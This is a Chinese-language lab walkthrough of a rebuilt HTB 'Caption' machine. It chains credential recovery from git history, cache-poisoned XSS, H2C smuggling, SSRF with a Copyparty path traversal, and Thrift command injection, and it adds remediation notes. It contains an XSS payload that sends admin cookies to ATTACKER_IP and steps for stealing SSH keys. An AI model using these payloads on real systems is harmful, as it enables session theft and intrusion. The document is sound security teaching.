# Caption — 攻击链母稿

<!-- TTP-WRITEUP:COMMON:BEGIN -->

本案例是对 HTB Caption 的单机 Linux Docker 教学重建。目标域名统一使用 \`caption.ttp\`。将目标地址加入攻击机 hosts：

    <TARGET_IP> caption.ttp

对外入口为 SSH 22/tcp、Caption Portal 80/tcp 和 GitBucket 8080/tcp。Varnish、Flask、Copyparty 与 Thrift 仅监听目标本机 loopback。

先枚举公开服务：

    nmap -Pn -sC -sV -p 22,80,8080 caption.ttp

本机使用四个独立的阶段 Flag。Web 与 Proxy 是 TryToPwn 为了让缓存投毒和代理协议边界分别成为可提交的学习目标而增加的 checkpoint；User 与 Root 对应 Linux 运维账户和系统管理员的权限边界。它们不是 HTB 原题额外的 Flag。

原题公开资料并未提供完整的 Caption Portal 和 Go Logservice 源码。因此，Portal 的业务路由、普通数据和日志处理服务是依据公开 Writeup 重建的应用层；GitBucket、HAProxy、Varnish、Copyparty、Apache Thrift 则使用固定的真实上游版本。目标内的定时管理员浏览器和固定监控缓存键是为单容器环境加入的可重复触发机制，不应描述成已证实的原题实现。

<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web -->

## Web 阶段：Git 历史、共享缓存与管理员浏览器

### 从公开 GitBucket 仓库恢复门户账户

访问：

    http://caption.ttp:8080/

GitBucket 的仓库允许匿名读取。不要把 root:root 当作有效凭据：镜像初始化时已随机修改 GitBucket 管理员密码，但公开仓库仍可克隆。

获取门户仓库及其提交历史：

    git clone http://caption.ttp:8080/git/root/Caption-Portal.git
    cd Caption-Portal
    git log --oneline --all

检查旧版代理配置：

    git show <initial-commit>:config/haproxy/haproxy.cfg

初始提交中的 HAProxy 用户列表曾保存 Margo 的 HTTP 认证口令。后续提交删除了这项配置，因此只查看当前文件会错过历史凭据。使用旧提交中恢复的口令登录 Caption Portal：

    Username: margo
    Password: vFr&cS2#0!

Margo 是普通运维账户。登录后可以查看防火墙、路由器和服务台页面，但没有 Supervisor 权限。页面功能由 Flask 应用和 SQLite 数据库实际提供；不是静态 HTML 演示。

### 识别 Varnish 的缓存条件

检查当前仓库中的 \`config/varnish/default.vcl\`。Varnish 对 \`/firewalls\` 的特定监控请求启用缓存，缓存有效期为 120 秒。Varnish 默认缓存键包含请求 Host 与 URL，但没有把 \`X-Forwarded-Host\` 纳入缓存键。

Firewalls 页面从该转发请求头取得脚本资源的来源值，并把它插入 HTML 的 \`script src\` 属性。模板没有对该值进行 HTML 属性上下文编码。由于页面响应可以被共享缓存，攻击者控制的请求头能够影响随后取到相同缓存对象的管理员浏览器。

Varnish 配置还定义了一个自定义缓存清理方法：

    curl -i -X XCGFULLBAN -H 'Host: caption.ttp' http://caption.ttp/

清理旧对象后，向管理员浏览器使用的同一缓存键写入带有恶意属性内容的响应。这个重建环境把监控键固定为 \`ip=10.10.10.10\`，以便单个 Docker 目标内稳定重现跨用户缓存命中；该固定键属于 TTP 的确定性测试扩展。

在攻击机启动一个 HTTP 回调接收端，然后发送带有 XSS 内容的 \`X-Forwarded-Host\` 请求头：

    curl -i \
      -H 'Host: caption.ttp' \
      -H "X-Forwarded-Host: \"><img src=x onerror=\"fetch('http://ATTACKER_IP:8000/?c='+encodeURIComponent(document.cookie))\">" \
      'http://caption.ttp/firewalls?ip=10.10.10.10'

关键不是让响应直接回显给攻击者，而是让 Varnish 缓存这份响应。目标内的管理员浏览器会以 Supervisor 身份登录，并周期性访问相同的监控 URL。缓存命中后，浏览器解析被污染的脚本属性，执行注入的事件处理代码。门户 Cookie 没有设置 HttpOnly，因此脚本能够读取管理员的 \`session\` JWT 并将其发送到攻击机。

从回调记录中提取完整的 session Cookie。随后使用该 Cookie 请求主管审计页面：

    curl -i -H 'Cookie: session=<ADMIN_JWT>' \
      http://caption.ttp/admin/audit

审计页面中 \`network-review\` 记录保存了本阶段 Web Flag。此 Flag 是 TTP 添加到真实审计业务记录中的阶段 checkpoint。

### 漏洞根因与修复

缓存投毒并不是简单地“缓存了恶意内容”。成立条件包括：请求头能影响后端响应、该请求头没有参与缓存键、响应会被共享缓存，以及另一个具有更高权限的浏览器会请求相同缓存对象。缺少其中任一条件，跨用户影响都可能不成立。

应避免把未受信任的转发请求头直接拼入 HTML。若业务确实需要转发主机信息，应由可信代理覆盖客户端传入值，并在输出时按 HTML 属性上下文正确编码。对于缓存，应明确声明哪些请求头会改变响应，并将它们纳入缓存键或直接对个性化响应禁用共享缓存。会话 Cookie 还应设置 HttpOnly，降低脚本读取会话凭据的能力。

<!-- TTP-WRITEUP:STAGE:END web -->

<!-- TTP-WRITEUP:STAGE:BEGIN proxy -->

## Proxy 阶段：H2C Upgrade 与内部日志

### 区分普通 HTTP ACL 与后端协议处理

使用上阶段获得的管理员 JWT。通过普通 HTTP 访问以下路径时，HAProxy 会在前端拒绝请求：

    curl -i -H 'Cookie: session=<ADMIN_JWT>' http://caption.ttp/logs
    curl -i -H 'Cookie: session=<ADMIN_JWT>' http://caption.ttp/download

双斜杠路径也已被当前配置拒绝。这里的关键不再是路径规范化，而是代理如何处理 HTTP/1.1 到 HTTP/2 cleartext（H2C）的协议升级。

H2C Upgrade 先以 HTTP/1.1 请求建立连接，再在同一连接上发送 HTTP/2 帧。当前 HAProxy 会把 Upgrade 转发给支持 H2C 的 Varnish 后端。前端 ACL 检查的是初始 HTTP/1.1 请求；隧道建立后，后续 HTTP/2 请求由后端继续处理，不能假设它们会重新经过前端的同一条路径 ACL。

获取 BishopFox 的 h2csmuggler：

    git clone https://github.com/BishopFox/h2csmuggler.git
    cd h2csmuggler
    python3 -m pip install h2

先验证代理是否转发 H2C Upgrade：

    python3 h2csmuggler.py -x http://caption.ttp --test

再携带管理员 Cookie，通过隧道请求受保护的 Logs 页面：

    python3 h2csmuggler.py \
      -x http://caption.ttp \
      -H 'Cookie: session=<ADMIN_JWT>' \
      http://caption.ttp/logs

Logs 页面提供内部文件下载链接。使用页面中的 Connection audit 入口，读取 loopback Copyparty 服务中的连接审计日志：

    python3 h2csmuggler.py \
      -x http://caption.ttp \
      -H 'Cookie: session=<ADMIN_JWT>' \
      'http://caption.ttp/download?url=http%3A%2F%2F127.0.0.1%3A3923%2Fssh_logs%2Fconnection-audit.log'

下载结果包含 Proxy 阶段 Flag。这个 checkpoint 是 TTP 加入连接审计日志的教学记录。

### H2C 隧道的安全边界

H2C 本身不是漏洞。只有当边缘代理依赖初始请求执行访问控制，却又把升级后的 HTTP/2 请求交给另一个具有不同路由或 ACL 规则的后端时，隧道才可能形成访问控制绕过。

修复时应在边缘代理终止或拒绝不需要的 Upgrade 请求，不要盲目转发用户提供的 \`Connection\` 与 \`Upgrade\` 头。若后端确实需要 H2C，应在后端同样实施访问控制，并验证协议升级前后路由、身份和权限规则保持一致。本阶段属于 H2C request tunneling，不是 CL.TE、TE.CL 或 Transfer-Encoding 混淆。

<!-- TTP-WRITEUP:STAGE:END proxy -->

<!-- TTP-WRITEUP:STAGE:BEGIN user -->

## User 阶段：SSRF 到 Copyparty 路径遍历

### 从下载功能到 loopback 文件服务

Logs 页面的下载入口由 Flask 服务端发起 HTTP 请求。请求目标由 URL 参数决定，因此这项功能并不局限于访问公开网站。通过前一阶段获得的管理员 Cookie，可以让后端访问只绑定在目标本机 loopback 的 Copyparty 服务：

    http://127.0.0.1:3923/

Copyparty 的服务进程以 Margo 身份运行，且只将 \`/home/margo/logs\` 作为只读卷公开。只读卷并不等于进程被限制在该目录中；操作系统权限仍决定进程能够读取哪些文件。

该目标固定使用 Copyparty 1.8.1。此版本低于 1.8.2，受 CVE-2023-37474 影响。漏洞位于 \`.cpr\` 子路径：经过编码的绝对路径可以逃出配置的 Web 卷，读取 Copyparty 进程本身有权限访问的文件。

先构造 Copyparty 的内部文件 URL：

    http://127.0.0.1:3923/.cpr/%2Fhome%2Fmargo%2F.ssh%2Fid_ecdsa

再对整个内层 URL 进行 URL 编码，将它放入 Portal 的 \`/download?url=\` 参数，通过 H2C 隧道访问。注意这里存在两层 URL 解析：外层查询参数需要先被 Flask 解码一次，内层的 \`%2F\` 才能原样到达 Copyparty。

取得私钥后保存到攻击机，并限制文件权限：

    chmod 600 id_ecdsa

使用该密钥登录 Margo：

    ssh -i id_ecdsa margo@caption.ttp

读取普通运维账户的 Flag：

    cat /home/margo/user.txt

### 文件读取的权限边界

CVE-2023-37474 允许读取 Copyparty 进程在操作系统权限范围内能够访问的文件，不会自动提升进程身份。Copyparty 以 Margo 身份运行，因此它能够读取 Margo 的 SSH 私钥，却不能读取 root-only 的 \`/root/root.txt\`。

修复方式是升级到 Copyparty 1.8.2 或更高版本，并避免让文件服务进程持有超出其业务需要的文件权限。对服务端下载功能，应限制目标协议、主机、端口和重定向行为；仅检查 URL 字符串是否以 \`http://\` 开头并不能构成 SSRF 防护。

<!-- TTP-WRITEUP:STAGE:END user -->

<!-- TTP-WRITEUP:STAGE:BEGIN root -->

## Root 阶段：Apache Thrift 日志处理命令注入

### 从 SSH 本地端口转发发现 Thrift 服务

Margo 的 SSH 配置允许建立到本机 Thrift 服务的本地端口转发。将目标的 loopback TCP/9090 映射到攻击机：

    ssh -i id_ecdsa -L 9090:127.0.0.1:9090 margo@caption.ttp

查看 GitBucket 中公开的 Logservice 仓库：

    git clone http://caption.ttp:8080/git/root/Logservice.git
    cd Logservice

\`log_service.thrift\` 定义了 \`ReadLogFile(filePath)\` 方法。Go 实现会打开调用者指定的日志文件，逐行读取，并从记录中提取 IP 地址和 User-Agent 字段。

服务端随后把提取到的字段拼入一条 shell 命令，并通过 \`/bin/sh -c\` 执行。问题不在于 Thrift 协议本身，而在于程序把日志数据当成了 shell 程序文本的一部分。单引号只在没有被输入闭合时才能提供保护；一旦 User-Agent 能够结束原有字符串，后续内容就会被 shell 当作新的命令解析。

### 触发处理流程

在 Margo 可写的位置创建符合服务端解析格式的日志文件。记录中必须包含可识别的 IP 字段，以及 JSON 格式的 \`user-agent\` 字段。将能够闭合 shell 单引号上下文的内容放入 User-Agent，然后通过 Thrift 客户端调用 \`ReadLogFile\` 并传入该文件路径。

由于 Thrift 服务进程以 root 身份运行，注入命令也继承该进程的权限。验证权限边界时，检查命令执行后的有效 UID，再读取管理员文件：

    id
    cat /root/root.txt

### 根因与修复

把用户可控字段拼接进 shell 命令是根本原因。对这类日志处理，优先使用 Go 的文件和字符串 API 完成格式化，完全避免调用 shell。如果确实需要启动外部程序，应使用固定可执行文件和独立参数数组，不要把用户输入拼成命令字符串。即使字段经过 JSON 解析，也不意味着它已经适合 shell 上下文；JSON 语法与 shell 引号规则是两套完全不同的解析机制。

本阶段取得的是容器内 root 权限，不涉及 Docker socket、宿主机挂载或容器逃逸。

<!-- TTP-WRITEUP:STAGE:END root -->
